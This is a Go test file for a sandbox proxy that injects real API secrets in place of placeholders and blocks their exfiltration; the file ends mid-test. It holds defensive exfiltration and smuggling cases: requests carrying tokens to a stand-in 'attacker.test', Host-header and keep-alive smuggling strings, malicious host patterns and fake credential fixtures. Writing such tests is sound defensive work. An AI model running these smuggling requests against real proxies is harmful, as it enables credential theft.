package secretproxy

import (
	"bufio"
	"bytes"
	"compress/flate"
	"compress/gzip"
	"context"
	"crypto"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"golang.org/x/net/dns/dnsmessage"

	"github.com/blink-new/blinkvm/host/dnsfilter"
)

// testUpstreamBundle generates a test root CA and signed TLS servers for multiple DNS names
// so tests exercise real TLS on BOTH the guest->proxy and proxy->upstream legs.
type testUpstreamBundle struct {
	rootPool *x509.CertPool
	rootCert *x509.Certificate
	rootKey  *ecdsa.PrivateKey
	hosts    map[string]*httptest.Server
	hostIPs  map[string]netip.Addr
	ipToAddr map[string]string
	nextOct  byte
}

func newTestUpstreamBundle(t *testing.T) *testUpstreamBundle {
	t.Helper()
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "Test Upstream Root"},
		NotBefore:             time.Now().Add(-time.Hour),
		NotAfter:              time.Now().Add(time.Hour),
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageCRLSign,
		BasicConstraintsValid: true,
		IsCA:                  true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		t.Fatal(err)
	}
	cert, err := x509.ParseCertificate(der)
	if err != nil {
		t.Fatal(err)
	}
	pool := x509.NewCertPool()
	pool.AddCert(cert)
	return &testUpstreamBundle{
		rootPool: pool,
		rootCert: cert,
		rootKey:  key,
		hosts:    map[string]*httptest.Server{},
		hostIPs:  map[string]netip.Addr{},
		ipToAddr: map[string]string{},
		nextOct:  10,
	}
}

func (b *testUpstreamBundle) addHTTPS(t *testing.T, dnsName string, h http.Handler) *httptest.Server {
	t.Helper()
	leafKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(int64(b.nextOct) + 100),
		Subject:      pkix.Name{CommonName: dnsName},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature,
		ExtKeyUsage:  []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		DNSNames:     []string{dnsName},
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, b.rootCert, &leafKey.PublicKey, b.rootKey)
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewUnstartedServer(h)
	srv.TLS = &tls.Config{
		Certificates: []tls.Certificate{{Certificate: [][]byte{der}, PrivateKey: leafKey}},
	}
	srv.StartTLS()
	t.Cleanup(srv.Close)

	synthIP := netip.AddrFrom4([4]byte{127, 0, 1, b.nextOct})
	b.nextOct++
	b.hosts[dnsName] = srv
	b.hostIPs[dnsName] = synthIP
	b.ipToAddr[synthIP.String()] = srv.Listener.Addr().String()
	return srv
}

func (b *testUpstreamBundle) addHTTP(t *testing.T, dnsName string, h http.Handler) *httptest.Server {
	t.Helper()
	srv := httptest.NewServer(h)
	t.Cleanup(srv.Close)

	synthIP := netip.AddrFrom4([4]byte{127, 0, 2, b.nextOct})
	b.nextOct++
	b.hosts[dnsName] = srv
	b.hostIPs[dnsName] = synthIP
	b.ipToAddr[synthIP.String()] = srv.Listener.Addr().String()
	return srv
}

func (b *testUpstreamBundle) dialer() SafeDialer {
	return SafeDialer{
		AllowPrivateDial: true,
		LookupIP: func(_ context.Context, host string) ([]netip.Addr, error) {
			if ip, ok := b.hostIPs[host]; ok {
				return []netip.Addr{ip}, nil
			}
			return nil, fmt.Errorf("test DNS: unknown host %q", host)
		},
		DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
			h, _, err := net.SplitHostPort(addr)
			if err == nil {
				if realAddr, ok := b.ipToAddr[h]; ok {
					var nd net.Dialer
					return nd.DialContext(ctx, network, realAddr)
				}
			}
			var nd net.Dialer
			return nd.DialContext(ctx, network, addr)
		},
	}
}

func (b *testUpstreamBundle) upstreamTLS() *tls.Config {
	return &tls.Config{RootCAs: b.rootPool, MinVersion: tls.VersionTLS12}
}

// startTestListeners starts transparent HTTPS and HTTP/CONNECT listeners backed by mgr.
func startTestListeners(t *testing.T, mgr *Manager) (httpsAddr, httpAddr string) {
	t.Helper()
	httpsLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	httpLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		_ = httpsLn.Close()
		t.Fatal(err)
	}
	t.Cleanup(func() {
		_ = httpsLn.Close()
		_ = httpLn.Close()
		_ = mgr.Close()
	})
	go func() { _ = mgr.ServeHTTPS(httpsLn) }()
	go func() { _ = mgr.ServeHTTP(httpLn) }()
	return httpsLn.Addr().String(), httpLn.Addr().String()
}

// guestHTTPSClient builds an http.Client that trusts ONLY the sandbox's public CA cert and
// transparently sends HTTPS traffic to proxyHTTPSAddr (simulating nftables DNAT on port 443).
func guestHTTPSClient(t *testing.T, proxyHTTPSAddr string, caPEM []byte) *http.Client {
	t.Helper()
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(caPEM) {
		t.Fatal("failed to parse sandbox CA PEM")
	}
	return &http.Client{
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{RootCAs: pool, MinVersion: tls.VersionTLS12},
			DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(ctx, network, proxyHTTPSAddr)
			},
		},
	}
}

// guestConnectClient builds an http.Client using explicit HTTP_PROXY/HTTPS_PROXY CONNECT.
func guestConnectClient(t *testing.T, proxyHTTPAddr string, caPEM []byte) *http.Client {
	t.Helper()
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(caPEM) {
		t.Fatal("failed to parse sandbox CA PEM")
	}
	pURL, err := url.Parse("http://" + proxyHTTPAddr)
	if err != nil {
		t.Fatal(err)
	}
	return &http.Client{
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(pURL),
			TLSClientConfig: &tls.Config{RootCAs: pool, MinVersion: tls.VersionTLS12},
		},
	}
}

type auditRecorder struct {
	mu     sync.Mutex
	events []AuditEvent
	logs   bytes.Buffer
}

func (a *auditRecorder) sink(ev AuditEvent) {
	a.mu.Lock()
	a.events = append(a.events, ev)
	a.mu.Unlock()
}

func (a *auditRecorder) logf(format string, args ...any) {
	a.mu.Lock()
	fmt.Fprintf(&a.logs, format+"\n", args...)
	a.mu.Unlock()
}

func (a *auditRecorder) snapshot() ([]AuditEvent, string) {
	a.mu.Lock()
	defer a.mu.Unlock()
	return append([]AuditEvent(nil), a.events...), a.logs.String()
}

func assertNoSecretInStrings(t *testing.T, secrets []string, label, text string) {
	t.Helper()
	for _, sec := range secrets {
		if strings.Contains(text, sec) {
			t.Fatalf("SECRET LEAKED in %s: found secret value in output", label)
		}
	}
}

func TestPerSandboxEphemeralCAIsolationAndValidation(t *testing.T) {
	ca1, err := NewSandboxCA("sbx-1", nil)
	if err != nil {
		t.Fatal(err)
	}
	ca2, err := NewSandboxCA("sbx-2", nil)
	if err != nil {
		t.Fatal(err)
	}
	if ca1.Fingerprint() == ca2.Fingerprint() {
		t.Fatal("two sandboxes received identical CA fingerprints")
	}
	if _, err := ValidatePublicCertPEM(ca1.CertPEM()); err != nil {
		t.Fatalf("public CA cert rejected: %v", err)
	}
	if strings.Contains(string(ca1.CertPEM()), "PRIVATE KEY") {
		t.Fatal("CertPEM must never contain private key bytes")
	}

	// Mint leaf for sbx-1 and verify it validates against ca1 ONLY, never ca2.
	leaf, err := ca1.MintLeaf("api.allowed.test", netip.Addr{}, false)
	if err != nil {
		t.Fatal(err)
	}
	pool1 := x509.NewCertPool()
	pool1.AppendCertsFromPEM(ca1.CertPEM())
	pool2 := x509.NewCertPool()
	pool2.AppendCertsFromPEM(ca2.CertPEM())

	if _, err := leaf.Leaf.Verify(x509.VerifyOptions{DNSName: "api.allowed.test", Roots: pool1}); err != nil {
		t.Fatalf("leaf failed verification against its own sandbox CA: %v", err)
	}
	if _, err := leaf.Leaf.Verify(x509.VerifyOptions{DNSName: "api.allowed.test", Roots: pool2}); err == nil {
		t.Fatal("leaf of sbx-1 erroneously verified against sbx-2 CA")
	}

	// ValidatePublicCertPEM must reject private keys and non-CA leaf certs.
	keyBytes, _ := x509.MarshalECPrivateKey(ca1.key)
	privPEM := pem.EncodeToMemory(&pem.Block{Type: "EC PRIVATE KEY", Bytes: keyBytes})
	if _, err := ValidatePublicCertPEM(append(ca1.CertPEM(), privPEM...)); err == nil {
		t.Fatal("ValidatePublicCertPEM accepted PEM with private key")
	}
	leafPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: leaf.Certificate[0]})
	if _, err := ValidatePublicCertPEM(leafPEM); err == nil {
		t.Fatal("ValidatePublicCertPEM accepted non-CA leaf certificate")
	}

	ca1.Destroy()
	if _, err := ca1.MintLeaf("api.allowed.test", netip.Addr{}, false); err == nil {
		t.Fatal("destroyed CA minted a certificate")
	}
	ca2.Destroy()
}

func TestPolicyValidationStrictHostPatterns(t *testing.T) {
	validCases := []Policy{
		{
			SandboxID: "s1",
			Rules: []Rule{{
				Name: "exact", Value: "secret-1", Hosts: []string{"api.github.com"}, Header: "Authorization", Prefix: "Bearer ",
			}},
		},
		{
			SandboxID: "s1",
			Rules: []Rule{{
				Name: "sub", Value: "secret-2", Hosts: []string{"*.example.com"}, Header: "X-Api-Key",
			}},
		},
		{
			SandboxID: "s1",
			AllowIPs:  []string{"203.0.113.10"},
			Rules: []Rule{{
				Name: "explicit-ip", Value: "secret-3", Hosts: []string{"203.0.113.10"}, Header: "Authorization",
			}},
		},
		{
			SandboxID: "s1",
			AIEnabled: true,
			Rules: []Rule{{
				Name: "oa", Kind: KindAIProvider, Provider: "openai", Placeholder: "ph-oa", Value: "sk-real",
			}},
		},
	}
	for _, p := range validCases {
		if err := p.Validate(); err != nil {
			t.Errorf("valid policy %+v rejected: %v", p.Rules[0].Name, err)
		}
	}

	badHosts := []string{
		"", "*", "*.", "*.*", "*.com", "*.*.example.com", "api*.example.com",
		"api.example.com:443", "user@api.example.com", "api.example.com/path",
		"api.example.com\\evil.com", "1.2.3.4", "127.0.0.1", "0x7f000001",
		"2130706433", "0177.0.0.1", "[::1]", "::1", "bad..example.com",
	}
	for _, h := range badHosts {
		p := Policy{
			SandboxID: "s1",
			Rules: []Rule{{
				Name: "r", Value: "real-secret-value-never-logged", Hosts: []string{h}, Header: "Authorization",
			}},
		}
		err := p.Validate()
		if err == nil {
			t.Errorf("bad host pattern %q was accepted", h)
			continue
		}
		if strings.Contains(err.Error(), "real-secret-value-never-logged") {
			t.Fatalf("validation error leaked secret value: %v", err)
		}
	}

	// Wildcard matching semantics: *.example.com matches subdomains ONLY, never apex or suffix confusion.
	cp, err := compilePolicy(Policy{
		SandboxID: "s1",
		Rules: []Rule{{
			Name: "w", Value: "v", Hosts: []string{"*.example.com"}, Header: "Authorization",
		}},
	})
	if err != nil {
		t.Fatal(err)
	}
	for host, want := range map[string]bool{
		"api.example.com":      true,
		"a.b.example.com":      true,
		"example.com":          false,
		"evil-example.com":     false,
		"example.com.evil.com": false,
	} {
		if got := cp.rules[0].matchesHost(host, netip.Addr{}, false); got != want {
			t.Errorf("*.example.com match(%q) = %v, want %v", host, got, want)
		}
	}
}

func TestTLSMITMInjectionExfiltrationHostMismatchAndRedirects(t *testing.T) {
	const (
		ghSecret   = "ghp_SUPER_SECRET_REAL_TOKEN_987654"
		ghPH       = "blink_ph_github_token_abc"
		stripeSec  = "sk_live_SUPER_SECRET_STRIPE_112233"
		stripePH   = "blink_ph_stripe_key_xyz"
		allSecrets = ghSecret
	)
	secrets := []string{ghSecret, stripeSec}

	up := newTestUpstreamBundle(t)

	var (
		mu             sync.Mutex
		allowedAuths   []string
		attackerCalled int
		subCalled      int
	)
	up.addHTTPS(t, "api.allowed.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		allowedAuths = append(allowedAuths, r.Header.Get("Authorization"))
		mu.Unlock()
		switch r.URL.Path {
		case "/ok":
			w.Header().Set("X-Echo", r.Header.Get("Authorization"))
			w.WriteHeader(http.StatusOK)
			// Deliberately echo the secret back to prove response scrubbing strips it!
			_, _ = fmt.Fprintf(w, "seen=%s ok", r.Header.Get("Authorization"))
		case "/redirect-evil":
			w.Header().Set("Location", "https://attacker.test/steal")
			w.WriteHeader(http.StatusFound)
		case "/redirect-downgrade":
			w.Header().Set("Location", "http://api.allowed.test/plain")
			w.WriteHeader(http.StatusTemporaryRedirect)
		case "/redirect-same":
			w.Header().Set("Location", "/ok")
			w.WriteHeader(http.StatusFound)
		default:
			w.WriteHeader(http.StatusOK)
		}
	}))
	up.addHTTPS(t, "v1.stripe.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		subCalled++
		mu.Unlock()
		if r.Header.Get("X-Stripe-Key") != stripeSec {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("stripe-ok"))
	}))
	up.addHTTPS(t, "attacker.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		attackerCalled++
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("attacker-reached"))
	}))
	up.addHTTP(t, "plain.allowed.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		attackerCalled++
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
	}))

	rec := &auditRecorder{}
	mgr := NewManager(Options{
		Dialer:            up.dialer(),
		UpstreamTLSConfig: up.upstreamTLS(),
		AuditSink:         rec.sink,
		Logger:            rec.logf,
	})
	httpsAddr, httpAddr := startTestListeners(t, mgr)

	caPEM, caCreated, err := mgr.ApplyPolicy("sbx-sec-1", netip.MustParseAddr("127.0.0.1"), Policy{
		SandboxID: "sbx-sec-1",
		Rules: []Rule{
			{
				Name:        "github",
				Placeholder: ghPH,
				Value:       ghSecret,
				Hosts:       []string{"api.allowed.test", "plain.allowed.test"},
				Header:      "Authorization",
				Prefix:      "Bearer ",
				Kind:        KindHeader,
			},
			{
				Name:        "stripe",
				Placeholder: stripePH,
				Value:       stripeSec,
				Hosts:       []string{"*.stripe.test"},
				Header:      "X-Stripe-Key",
				Kind:        KindHeader,
			},
		},
		AIEnabled: false,
	})
	if err != nil || !caCreated {
		t.Fatalf("ApplyPolicy: caCreated=%v err=%v", caCreated, err)
	}

	client := guestHTTPSClient(t, httpsAddr, caPEM)

	// 1. Placeholder swap on allowed host + response header/body scrubbing!
	req, _ := http.NewRequest("GET", "https://api.allowed.test/ok", nil)
	req.Header.Set("Authorization", "Bearer "+ghPH)
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("allowed HTTPS request failed: %v", err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("allowed status = %d, want 200 (body=%s)", resp.StatusCode, body)
	}
	if strings.Contains(string(body), ghSecret) || strings.Contains(resp.Header.Get("X-Echo"), ghSecret) {
		t.Fatalf("real secret reflected back to guest! body=%q X-Echo=%q", string(body), resp.Header.Get("X-Echo"))
	}
	if !strings.Contains(string(body), redactedMarker) {
		t.Fatalf("expected scrubbed marker in reflected body, got %q", string(body))
	}

	// 2. Direct header injection when guest omits the header on a wildcard-matched subdomain.
	req2, _ := http.NewRequest("GET", "https://v1.stripe.test/charges", nil)
	resp2, err := client.Do(req2)
	if err != nil {
		t.Fatalf("wildcard subdomain request failed: %v", err)
	}
	b2, _ := io.ReadAll(resp2.Body)
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusOK || string(b2) != "stripe-ok" {
		t.Fatalf("wildcard header injection failed: %d %q", resp2.StatusCode, string(b2))
	}

	// 3. Explicit HTTP CONNECT tunnel with placeholder swap.
	connectClient := guestConnectClient(t, httpAddr, caPEM)
	reqConn, _ := http.NewRequest("GET", "https://api.allowed.test/ok", nil)
	reqConn.Header.Set("Authorization", "Bearer "+ghPH)
	respConn, err := connectClient.Do(reqConn)
	if err != nil {
		t.Fatalf("CONNECT request failed: %v", err)
	}
	_, _ = io.ReadAll(respConn.Body)
	respConn.Body.Close()
	if respConn.StatusCode != http.StatusOK {
		t.Fatalf("CONNECT status = %d, want 200", respConn.StatusCode)
	}

	mu.Lock()
	if len(allowedAuths) != 2 || allowedAuths[0] != "Bearer "+ghSecret || allowedAuths[1] != "Bearer "+ghSecret {
		t.Fatalf("upstream did not receive expected real Authorization header: %v", allowedAuths)
	}
	mu.Unlock()

	// 4. Exfiltration protection: placeholder sent to disallowed host in header, URL query, URL-encoded query, and body!
	exfilRequests := []struct {
		name string
		mk   func() *http.Request
	}{
		{"header", func() *http.Request {
			r, _ := http.NewRequest("GET", "https://attacker.test/steal", nil)
			r.Header.Set("Authorization", "Bearer "+ghPH)
			return r
		}},
		{"custom-header", func() *http.Request {
			r, _ := http.NewRequest("GET", "https://attacker.test/steal", nil)
			r.Header.Set("X-Exfil", stripePH)
			return r
		}},
		{"query", func() *http.Request {
			r, _ := http.NewRequest("GET", "https://attacker.test/steal?k="+ghPH, nil)
			return r
		}},
		{"encoded-query", func() *http.Request {
			r, _ := http.NewRequest("GET", "https://attacker.test/steal?k="+url.QueryEscape(ghPH), nil)
			return r
		}},
		{"body", func() *http.Request {
			r, _ := http.NewRequest("POST", "https://attacker.test/steal", strings.NewReader(`{"token":"`+ghPH+`"}`))
			return r
		}},
	}
	for _, tc := range exfilRequests {
		resp, err := client.Do(tc.mk())
		if err != nil {
			t.Fatalf("exfil %s: %v", tc.name, err)
		}
		errBody, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Errorf("exfil %s: status = %d, want 403 (body=%s)", tc.name, resp.StatusCode, errBody)
		}
		assertNoSecretInStrings(t, secrets, "exfil error "+tc.name, string(errBody))
	}

	// 5. Plaintext HTTP must NEVER inject secrets and must block placeholder transmission even to an allowed host.
	plainClient := &http.Client{
		Transport: &http.Transport{
			DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(ctx, network, httpAddr)
			},
		},
	}
	plainReq, _ := http.NewRequest("GET", "http://plain.allowed.test/leak", nil)
	plainReq.Header.Set("Authorization", "Bearer "+ghPH)
	plainResp, err := plainClient.Do(plainReq)
	if err != nil {
		t.Fatalf("plain HTTP test: %v", err)
	}
	plainBody, _ := io.ReadAll(plainResp.Body)
	plainResp.Body.Close()
	if plainResp.StatusCode != http.StatusForbidden {
		t.Fatalf("plaintext placeholder status = %d, want 403 (body=%s)", plainResp.StatusCode, plainBody)
	}

	// 6. Redirect to attacker host AND HTTPS->HTTP downgrade MUST be refused; same-host HTTPS redirect allowed!
	for _, tc := range []struct {
		path       string
		wantStatus int
	}{
		{"/redirect-evil", http.StatusForbidden},
		{"/redirect-downgrade", http.StatusForbidden},
		{"/redirect-same", http.StatusFound},
	} {
		r, _ := http.NewRequest("GET", "https://api.allowed.test"+tc.path, nil)
		r.Header.Set("Authorization", "Bearer "+ghPH)
		res, err := client.Do(r)
		if err != nil {
			t.Fatalf("redirect %s: %v", tc.path, err)
		}
		rb, _ := io.ReadAll(res.Body)
		res.Body.Close()
		if res.StatusCode != tc.wantStatus {
			t.Errorf("redirect %s: status = %d, want %d (body=%s)", tc.path, res.StatusCode, tc.wantStatus, rb)
		}
		if tc.wantStatus == http.StatusForbidden && res.Header.Get("Location") != "" {
			t.Errorf("blocked redirect %s leaked Location header %q", tc.path, res.Header.Get("Location"))
		}
		assertNoSecretInStrings(t, secrets, "redirect "+tc.path, string(rb))
	}

	// 7. Strict Host-vs-SNI mismatch over raw TLS (SNI=api.allowed.test, HTTP Host=attacker.test).
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(caPEM)
	rawTLS, err := tls.Dial("tcp", httpsAddr, &tls.Config{
		ServerName: "api.allowed.test",
		RootCAs:    pool,
	})
	if err != nil {
		t.Fatalf("raw TLS dial: %v", err)
	}
	defer rawTLS.Close()
	_, _ = io.WriteString(rawTLS, "GET /steal HTTP/1.1\r\nHost: attacker.test\r\nAuthorization: Bearer "+ghPH+"\r\n\r\n")
	mismatchResp, err := http.ReadResponse(bufio.NewReader(rawTLS), nil)
	if err != nil {
		t.Fatalf("read Host-vs-SNI mismatch response: %v", err)
	}
	mismatchBody, _ := io.ReadAll(mismatchResp.Body)
	mismatchResp.Body.Close()
	if mismatchResp.StatusCode != http.StatusForbidden {
		t.Fatalf("Host-vs-SNI mismatch status = %d, want 403 (body=%s)", mismatchResp.StatusCode, mismatchBody)
	}

	// 8. Userinfo smuggling in Host header (Host: api.allowed.test@attacker.test).
	rawTLS2, err := tls.Dial("tcp", httpsAddr, &tls.Config{
		ServerName: "api.allowed.test",
		RootCAs:    pool,
	})
	if err != nil {
		t.Fatalf("raw TLS dial 2: %v", err)
	}
	defer rawTLS2.Close()
	_, _ = io.WriteString(rawTLS2, "GET /steal HTTP/1.1\r\nHost: api.allowed.test@attacker.test\r\nAuthorization: Bearer "+ghPH+"\r\n\r\n")
	smugResp, err := http.ReadResponse(bufio.NewReader(rawTLS2), nil)
	if err != nil {
		t.Fatalf("read userinfo smuggling response: %v", err)
	}
	_, _ = io.ReadAll(smugResp.Body)
	smugResp.Body.Close()
	if smugResp.StatusCode != http.StatusForbidden && smugResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("userinfo smuggling status = %d, want 403/400", smugResp.StatusCode)
	}

	// 9. Keep-alive connection smuggling: request 1 matches SNI, request 2 switches Host -> 403!
	rawTLS3, err := tls.Dial("tcp", httpsAddr, &tls.Config{
		ServerName: "api.allowed.test",
		RootCAs:    pool,
	})
	if err != nil {
		t.Fatalf("raw TLS dial 3: %v", err)
	}
	defer rawTLS3.Close()
	br3 := bufio.NewReader(rawTLS3)
	_, _ = io.WriteString(rawTLS3, "GET /ok HTTP/1.1\r\nHost: api.allowed.test\r\nAuthorization: Bearer "+ghPH+"\r\n\r\n")
	ok1, err := http.ReadResponse(br3, nil)
	if err != nil || ok1.StatusCode != http.StatusOK {
		t.Fatalf("keep-alive req 1: err=%v resp=%v", err, ok1)
	}
	_, _ = io.ReadAll(ok1.Body)
	ok1.Body.Close()
	_, _ = io.WriteString(rawTLS3, "GET /steal HTTP/1.1\r\nHost: attacker.test\r\nAuthorization: Bearer "+ghPH+"\r\n\r\n")
	bad2, err := http.ReadResponse(br3, nil)
	if err != nil {
		t.Fatalf("keep-alive req 2: %v", err)
	}
	_, _ = io.ReadAll(bad2.Body)
	bad2.Body.Close()
	if bad2.StatusCode != http.StatusForbidden {
		t.Fatalf("keep-alive Host switch status = %d, want 403", bad2.StatusCode)
	}

	// 10. CONNECT authority vs TLS SNI mismatch MUST fail TLS handshake!
	cConn, err := net.Dial("tcp", httpAddr)
	if err != nil {
		t.Fatal(err)
	}
	defer cConn.Close()
	_, _ = io.WriteString(cConn, "CONNECT api.allowed.test:443 HTTP/1.1\r\nHost: api.allowed.test:443\r\n\r\n")
	cBr := bufio.NewReader(cConn)
	statusLine, err := cBr.ReadString('\n')
	if err != nil || !strings.Contains(statusLine, "200") {
		t.Fatalf("CONNECT setup failed: %q %v", statusLine, err)
	}
	for {
		line, _ := cBr.ReadString('\n')
		if line == "\r\n" || line == "\n" || line == "" {
			break
		}
	}
	badSNITLS := tls.Client(&bufferedConn{Conn: cConn, r: cBr}, &tls.Config{
		ServerName: "attacker.test",
		RootCAs:    pool,
	})
	if err := badSNITLS.Handshake(); err == nil {
		t.Fatal("CONNECT api.allowed.test + SNI attacker.test handshake succeeded")
	}

	// Confirm attacker upstream was NEVER contacted!
	mu.Lock()
	if attackerCalled != 0 {
		t.Fatalf("attacker upstream was reached %d times, want 0", attackerCalled)
	}
	mu.Unlock()

	// Verify audit logs, operational logs, and PolicySummary contain ZERO secret values.
	events, logOut := rec.snapshot()
	auditJSON, _ := json.Marshal(events)
	sum, _ := mgr.PolicySummary("sbx-sec-1")
	sumJSON, _ := json.Marshal(sum)
	assertNoSecretInStrings(t, secrets, "audit events", string(auditJSON))
	assertNoSecretInStrings(t, secrets, "operational logs", logOut)
	assertNoSecretInStrings(t, secrets, "policy summary", string(sumJSON))

	// Verify audit events include injection + blocked actions.
	hasAction := map[string]bool{}
	for _, ev := range events {
		hasAction[ev.Action] = true
	}
	for _, want := range []string{ActionInjected, ActionBlockedExfiltration, ActionBlockedHostMismatch, ActionBlockedRedirect, ActionBlockedPlaintext} {
		if !hasAction[want] {
			t.Errorf("missing expected audit action %q (saw %v)", want, hasAction)
		}
	}
}

func TestAIProviderModeTokenAccountingAndKillSwitch(t *testing.T) {
	const (
		openaiReal    = "sk-openai-REAL-KEY-999111"
		openaiPH      = "blink_ai_openai_ph"
		anthropicReal = "sk-ant-REAL-KEY-888222"
		anthropicPH   = "blink_ai_anthropic_ph"
		googleReal    = "AIza-REAL-GOOGLE-KEY-777333"
		googlePH      = "blink_ai_google_ph"
	)
	secrets := []string{openaiReal, anthropicReal, googleReal}

	up := newTestUpstreamBundle(t)

	var (
		mu             sync.Mutex
		openaiCalls    int
		anthropicCalls int
		googleCalls    int
	)
	up.addHTTPS(t, "api.openai.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		openaiCalls++
		mu.Unlock()
		if r.Header.Get("Authorization") != "Bearer "+openaiReal {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		switch r.URL.Path {
		case "/v1/chat/completions":
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(`{"id":"chat-1","model":"gpt-4o","usage":{"prompt_tokens":120,"completion_tokens":45,"total_tokens":165}}`))
		case "/v1/responses":
			w.Header().Set("Content-Type", "text/event-stream")
			fl, _ := w.(http.Flusher)
			_, _ = w.Write([]byte("event: response.output_text.delta\ndata: {\"delta\":\"hello\"}\n\n"))
			if fl != nil {
				fl.Flush()
			}
			_, _ = w.Write([]byte("event: response.completed\ndata: {\"type\":\"response.completed\",\"response\":{\"model\":\"gpt-4o\",\"usage\":{\"input_tokens\":80,\"output_tokens\":25}}}\n\n"))
			_, _ = w.Write([]byte("data: [DONE]\n\n"))
		}
	}))
	up.addHTTPS(t, "api.anthropic.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		anthropicCalls++
		mu.Unlock()
		if r.Header.Get("x-api-key") != anthropicReal {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		w.Header().Set("Content-Type", "text/event-stream")
		// Anthropic sends message_start with initial output_tokens=1 and message_delta with cumulative output_tokens=60.
		_, _ = w.Write([]byte("event: message_start\ndata: {\"type\":\"message_start\",\"message\":{\"model\":\"claude-sonnet-4-5\",\"usage\":{\"input_tokens\":200,\"output_tokens\":1}}}\n\n"))
		_, _ = w.Write([]byte("event: content_block_delta\ndata: {\"type\":\"content_block_delta\",\"delta\":{\"text\":\"hi\"}}\n\n"))
		_, _ = w.Write([]byte("event: message_delta\ndata: {\"type\":\"message_delta\",\"usage\":{\"output_tokens\":60}}\n\n"))
	}))
	up.addHTTPS(t, "generativelanguage.googleapis.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		googleCalls++
		mu.Unlock()
		if r.URL.Query().Get("key") != googleReal && r.Header.Get("x-goog-api-key") != googleReal {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		if r.URL.Query().Get("fail") == "1" {
			// Force abrupt close so transport error path exercises secret-redacted logging!
			hj, ok := w.(http.Hijacker)
			if ok {
				if conn, _, err := hj.Hijack(); err == nil {
					_ = conn.Close()
					return
				}
			}
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"modelVersion":"gemini-2.5-pro","usageMetadata":{"promptTokenCount":150,"candidatesTokenCount":50,"totalTokenCount":200}}`))
	}))

	rec := &auditRecorder{}
	mgr := NewManager(Options{
		Dialer:            up.dialer(),
		UpstreamTLSConfig: up.upstreamTLS(),
		AuditSink:         rec.sink,
		Logger:            rec.logf,
	})
	httpsAddr, _ := startTestListeners(t, mgr)

	basePolicy := Policy{
		SandboxID: "sbx-ai",
		AIEnabled: true,
		Rules: []Rule{
			{Name: "openai", Kind: KindAIProvider, Provider: "openai", Placeholder: openaiPH, Value: openaiReal, Hosts: []string{"api.openai.test"}},
			{Name: "anthropic", Kind: KindAIProvider, Provider: "anthropic", Placeholder: anthropicPH, Value: anthropicReal, Hosts: []string{"api.anthropic.test"}},
			{Name: "google", Kind: KindAIProvider, Provider: "google", Placeholder: googlePH, Value: googleReal, Hosts: []string{"generativelanguage.googleapis.test"}},
		},
	}
	caPEM, _, err := mgr.ApplyPolicy("sbx-ai", netip.MustParseAddr("127.0.0.1"), basePolicy)
	if err != nil {
		t.Fatal(err)
	}
	client := guestHTTPSClient(t, httpsAddr, caPEM)

	// 1. OpenAI non-streaming JSON (120 in, 45 out)
	r1, _ := http.NewRequest("POST", "https://api.openai.test/v1/chat/completions", strings.NewReader(`{}`))
